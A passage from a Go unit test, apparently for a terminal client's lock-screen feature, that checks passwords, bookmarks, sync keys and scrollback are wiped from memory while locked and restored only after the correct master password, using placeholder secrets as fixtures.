	if !app.ScreenLocked.Peek() || !app.MemEnclave.IsSealed() {
		t.Fatal("expected ScreenLocked=true and MemEnclave.IsSealed()=true")
	}
	if app.MasterPassword != "" {
		t.Fatalf("expected MasterPassword wiped from RAM while locked, got %q", app.MasterPassword)
	}
	if len(app.Bookmarks.Peek()) != 0 || len(app.QuickCommands.Peek()) != 0 || len(app.CommandHistory.Peek()) != 0 {
		t.Fatal("expected Bookmarks, QuickCommands, and CommandHistory scrubbed to empty in RAM while locked!")
	}
	if app.DataSync.OSSSecretKey.Peek() != "" || app.DataSync.PeerToken.Peek() != "" {
		t.Fatal("expected DataSync secrets wiped from RAM while locked!")
	}
	if tab.Term != nil && strings.Contains(tab.Term.Text(), "CONFIDENTIAL_SCROLLBACK_TOKEN_XYZ987") {
		t.Fatal("expected terminal scrollback buffer scrubbed while locked!")
	}

	// Wrong password must fail to unseal
	if app.AttemptUnlockWorkspace("WrongPassword123") {
		t.Fatal("expected wrong unlock password to be rejected")
	}
	if !app.MemEnclave.IsSealed() || len(app.Bookmarks.Peek()) != 0 {
		t.Fatal("expected enclave to remain sealed after failed password attempt")
	}

	// Correct password unseals X25519 private key via PBKDF2-SHA256 + AES-256-GCM and restores everything losslessly!
	if !app.AttemptUnlockWorkspace("UltraVault#Lock!2026") {
		t.Fatal("expected valid master password to unseal enclave and unlock workspace")
	}
	if app.MemEnclave.IsSealed() || app.ScreenLocked.Peek() {
		t.Fatal("expected enclave unsealed and ScreenLocked=false after valid unlock")
	}
	if len(app.Bookmarks.Peek()) != bmCountBefore || len(app.QuickCommands.Peek()) != qcCountBefore {
		t.Fatalf("expected %d bookmarks & %d snippets restored after unlock, got %d & %d",
			bmCountBefore, qcCountBefore, len(app.Bookmarks.Peek()), len(app.QuickCommands.Peek()))
	}
	restoredJSON, _ := json.Marshal(app.Bookmarks.Peek())
	if !bytes.Contains(restoredJSON, []byte("MyUltraSecretDBPass!")) {
		t.Fatal("expected secret DB URI credential restored losslessly upon authenticated unlock")
	}
	if app.DataSync.OSSSecretKey.Peek() != "SuperSecretOSSKey999" {
		t.Fatal("expected OSSSecretKey restored upon authenticated unlock")
	}
	if tab.Term != nil && !strings.Contains(tab.Term.Text(), "CONFIDENTIAL_SCROLLBACK_TOKEN_XYZ987") {
		t.Fatal("expected terminal scrollback restored upon authenticated unlock")
	}
}
